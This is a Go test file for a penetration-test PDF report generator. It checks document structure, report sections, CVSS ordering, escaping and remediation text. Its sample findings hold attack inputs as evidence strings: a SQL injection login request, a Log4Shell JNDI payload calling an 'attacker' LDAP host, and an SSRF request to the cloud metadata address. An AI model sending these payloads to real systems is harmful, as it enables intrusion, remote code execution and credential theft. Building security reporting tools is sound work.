package report

import (
	"bytes"
	"fmt"
	"regexp"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/M3-not/marvia/db"
	"github.com/M3-not/marvia/intel"
)

// checkPDFStructure verifies the pieces a viewer needs: header, trailer, a
// catalog, and an xref table whose offsets point at the objects they claim.
func checkPDFStructure(t *testing.T, b []byte) int {
	t.Helper()
	if !bytes.HasPrefix(b, []byte("%PDF-1.4")) {
		t.Fatalf("missing PDF header: %q", b[:min(16, len(b))])
	}
	if !bytes.HasSuffix(bytes.TrimSpace(b), []byte("%%EOF")) {
		t.Fatal("missing end-of-file trailer")
	}
	s := string(b)
	if !strings.Contains(s, "/Type /Catalog") || !strings.Contains(s, "/Type /Pages") {
		t.Fatal("missing catalog or pages object")
	}
	start := strings.LastIndex(s, "startxref")
	if start < 0 {
		t.Fatal("missing startxref")
	}
	var xref int
	if _, err := fmt.Sscanf(strings.TrimSpace(s[start+len("startxref"):]), "%d", &xref); err != nil {
		t.Fatalf("startxref is not a number: %v", err)
	}
	if xref <= 0 || xref >= len(b) {
		t.Fatalf("startxref %d is outside the file (%d bytes)", xref, len(b))
	}
	if !strings.HasPrefix(s[xref:], "xref") {
		t.Fatalf("startxref does not point at the xref table: %q", s[xref:xref+min(20, len(s)-xref)])
	}
	table := strings.TrimPrefix(s[xref+len("xref"):], "\n")
	header := strings.SplitN(table, "\n", 2)[0]
	var first, count int
	if _, err := fmt.Sscanf(strings.TrimSpace(header), "%d %d", &first, &count); err != nil {
		t.Fatalf("bad xref header %q: %v", header, err)
	}
	entries := strings.Split(strings.TrimSpace(strings.SplitN(table, "\n", 2)[1]), "\n")
	for i := 1; i < count; i++ {
		if i >= len(entries) {
			t.Fatalf("xref has %d entries, expected %d", len(entries), count)
		}
		off, err := strconv.Atoi(strings.TrimSpace(entries[i])[:10])
		if err != nil {
			t.Fatalf("xref entry %d is not an offset: %q", i, entries[i])
		}
		want := fmt.Sprintf("%d 0 obj", i)
		if off < 0 || off >= len(s) || !strings.HasPrefix(s[off:], want) {
			t.Fatalf("xref entry %d points at %d, which is not %q", i, off, want)
		}
	}
	m := regexp.MustCompile(`/Count (\d+)`).FindStringSubmatch(s)
	if m == nil {
		t.Fatal("no page count")
	}
	pages, _ := strconv.Atoi(m[1])
	if pages < 1 {
		t.Fatalf("page count = %d", pages)
	}
	return pages
}

func sampleFindings() []*db.DBFinding {
	now := time.Date(2026, 3, 1, 12, 0, 0, 0, time.UTC)
	return []*db.DBFinding{
		{
			ID: 1, VulnClass: "sql_injection", Name: "SQL injection in the login form",
			Severity: "medium", Summary: "An unauthenticated remote attacker can read the users table.",
			Evidence:           "curl -s 'https://shop.test/login?u=admin%27--'",
			VerificationStatus: db.VerificationVerified, TrafficCount: 2, PoELevel: 3, CreatedAt: now,
		},
		{
			ID: 2, VulnClass: "rce", Name: "Log4Shell in the API gateway",
			Severity: "critical", Summary: "JNDI lookup in a user-controlled header.",
			Evidence: "${jndi:ldap://attacker/x}", CreatedAt: now.Add(time.Hour),
		},
		{
			ID: 3, VulnClass: "information_disclosure", Name: "Version banner disclosure",
			Severity: "low", Summary: "The Server header reveals the framework version.",
			CreatedAt: now.Add(2 * time.Hour),
		},
	}
}

func TestPDFFindingsStructure(t *testing.T) {
	fs := sampleFindings()
	enrichment := map[int64]db.FindingEnrichment{
		2: {
			FindingID: 2, CVEID: "CVE-2021-44228", CVSSScore: 10.0,
			CVSSVector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
			Severity:   "critical", CWE: "502", AttackTactic: "Initial Access",
			AttackTacticID: "TA0001", AttackTechnique: "Exploit Public-Facing Application",
			AttackTechniqueID: "T1190", KillChainStage: intel.StageInitialAccess,
			Confidence: intel.ConfidenceHigh, State: intel.StateEnriched, NVDStatus: intel.NVDOK,
		},
	}
	out, err := PDFFindings(fs, PDFOptions{
		Title: "Acme Q1 assessment", Goal: "Assess the storefront",
		GeneratedAt: time.Date(2026, 3, 2, 9, 0, 0, 0, time.UTC),
		AssetCounts: map[string]int{"domain": 3, "site": 2},
		Scope:       []string{"https://shop.test", "https://api.shop.test"},
		Enrichment:  enrichment,
	})
	if err != nil {
		t.Fatal(err)
	}
	pages := checkPDFStructure(t, out)
	if pages < 3 {
		t.Errorf("pages = %d, want at least 3 for this report", pages)
	}
	s := string(out)
	for _, want := range []string{
		"Penetration Test Report", "Acme Q1 assessment", "Executive Summary", "Scope",
		"Methodology", "Findings Overview", "Finding Details", "Attack Path",
		"Remediation Roadmap", "Compliance Checklist", "Appendix",
		"CVE-2021-44228", "T1190", "CWE-502", "OWASP Top 10", "CWE Top 25",
		"SQL injection in the login form", "Log4Shell in the API gateway",
	} {
		if !strings.Contains(s, want) {
			t.Errorf("report does not contain %q", want)
		}
	}
	// The NVD-sourced finding is labelled as such; the others are estimates.
	if !strings.Contains(s, "NVD") {
		t.Error("NVD provenance is not stated")
	}
	if !strings.Contains(s, "local heuristic") {
		t.Error("heuristic provenance is not stated")
	}
}

// TestPDFExecutivePreset checks that the executive preset renders a summary-only
// report (cover, executive summary, top findings, remediation) and omits the
// deep technical sections the full report carries.
func TestPDFExecutivePreset(t *testing.T) {
	fs := sampleFindings()
	out, err := PDFFindings(fs, PDFOptions{
		Title: "Acme exec brief", GeneratedAt: time.Date(2026, 3, 2, 9, 0, 0, 0, time.UTC),
		Preset: "executive",
	})
	if err != nil {
		t.Fatal(err)
	}
	checkPDFStructure(t, out)
	s := string(out)
	for _, want := range []string{"Executive Summary", "Findings Overview", "Remediation Roadmap"} {
		if !strings.Contains(s, want) {
			t.Errorf("executive report is missing %q", want)
		}
	}
	for _, omit := range []string{"Methodology", "Finding Details", "Compliance Checklist", "Appendix"} {
		if strings.Contains(s, omit) {
			t.Errorf("executive report should omit %q", omit)
		}
	}
}

func TestPDFSortsByCVSSDescending(t *testing.T) {
	fs := sampleFindings()
	// Explicit scores make the expected order unambiguous: the sort must use
	// the enrichment CVSS, not the finding's severity label.
	out, err := PDFFindings(fs, PDFOptions{Title: "t", GeneratedAt: time.Now(), Enrichment: map[int64]db.FindingEnrichment{
		1: {FindingID: 1, CVSSScore: 5.3, Severity: "medium"},
		2: {FindingID: 2, CVSSScore: 9.8, Severity: "critical"},
		3: {FindingID: 3, CVSSScore: 2.1, Severity: "low"},
	}})
	if err != nil {
		t.Fatal(err)
	}
	s := string(out)
	// The detail section prints findings in CVSS order: Log4Shell (heuristic
	// RCE, highest) before the SQL injection, before the banner disclosure.
	// Index from the detail heading so the overview table does not interfere.
	detail := s[strings.Index(s, "5. Finding Details"):]
	iRCE := strings.Index(detail, "Log4Shell in the API gateway")
	iSQL := strings.Index(detail, "SQL injection in the login form")
	iLow := strings.Index(detail, "Version banner disclosure")
	if iRCE < 0 || iSQL < 0 || iLow < 0 {
		t.Fatalf("findings missing from the detail section (rce=%d sql=%d low=%d)", iRCE, iSQL, iLow)
	}
	if !(iRCE < iSQL && iSQL < iLow) {
		t.Errorf("findings are not ordered by CVSS: rce=%d sql=%d low=%d", iRCE, iSQL, iLow)
	}
}

func TestPDFEmptyReport(t *testing.T) {
	out, err := PDFFindings(nil, PDFOptions{Title: "empty"})
	if err != nil {
		t.Fatal(err)
	}
	checkPDFStructure(t, out)
	s := string(out)
	if !strings.Contains(s, "No vulnerabilities were confirmed") {
		t.Error("empty report does not say so")
	}
	if !strings.Contains(s, "not-tested") {
		t.Error("compliance checklist should mark untested controls")
	}
}

func TestPDFEscapesAndTransliterates(t *testing.T) {
	fs := []*db.DBFinding{{
		ID: 9, VulnClass: "xss", Name: "XSS (reflected) \\ backslash",
		Severity: "high", Summary: "Проверка 日本語 payload", CreatedAt: time.Now(),
	}}
	out, err := PDFFindings(fs, PDFOptions{Title: "t"})
	if err != nil {
		t.Fatal(err)
	}
	checkPDFStructure(t, out)
	s := string(out)
	if !strings.Contains(s, `XSS \(reflected\) \\ backslash`) {
		t.Error("parentheses and backslashes are not escaped in the PDF string")
	}
	if strings.Contains(s, "日本語") {
		t.Error("non-Latin text was written raw; the standard fonts cannot render it")
	}
	if !strings.Contains(s, "???") {
		t.Error("non-Latin runes were not replaced with a visible placeholder")
	}
}

func TestWrapHonoursWidth(t *testing.T) {
	long := strings.Repeat("word ", 60) + strings.Repeat("x", 300)
	lines := wrap(long, 9, 200)
	if len(lines) < 3 {
		t.Fatalf("wrap produced %d lines", len(lines))
	}
	for _, l := range lines {
		if w := textWidth(l, 9); w > 201 {
			t.Errorf("line %q is %.1fpt wide, over the 200pt limit", l, w)
		}
	}
}

func TestRemediationCoversKnownClasses(t *testing.T) {
	for _, class := range []string{"sql_injection", "xss", "idor", "ssrf", "rce", "unknown-thing"} {
		steps := Remediation(class, "")
		if len(steps) < 2 {
			t.Errorf("class %q got %d remediation steps", class, len(steps))
		}
	}
	if got := Remediation("sqli", ""); !strings.Contains(strings.Join(got, " "), "parameterized") {
		t.Errorf("SQL injection advice = %v", got)
	}
}

func TestPDFTaskReportAdapter(t *testing.T) {
	// The task-report path feeds exploration nodes plus quality rows; the PDF
	// must render the same finding through that adapter.
	node := &db.Node{ID: 7, Kind: "finding", CreatedAt: time.Now()}
	node.Payload = []byte(`{"vulnclass":"ssrf","name":"SSRF in the avatar importer","severity":"high","summary":"The server fetches arbitrary URLs.","evidence":{"poc":"POST /avatar {\"url\":\"http://169.254.169.254/\"}"}}`)
	out, err := PDF(Input{
		Title: "task report", GeneratedAt: time.Now(),
		Findings: []*db.Node{node},
		Quality:  map[int64]db.FindingQuality{7: {FindingMeta: db.FindingMeta{ID: 11, TrafficCount: 1}, PoeLevel: 2, VerificationStatus: db.VerificationVerified}},
	})
	if err != nil {
		t.Fatal(err)
	}
	checkPDFStructure(t, out)
	s := string(out)
	if !strings.Contains(s, "SSRF in the avatar importer") || !strings.Contains(s, "169.254.169.254") {
		t.Error("task-report finding missing from the PDF")
	}
	if !strings.Contains(s, "T1090") {
		t.Error("ATT&CK mapping missing from the task-report PDF")
	}
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}
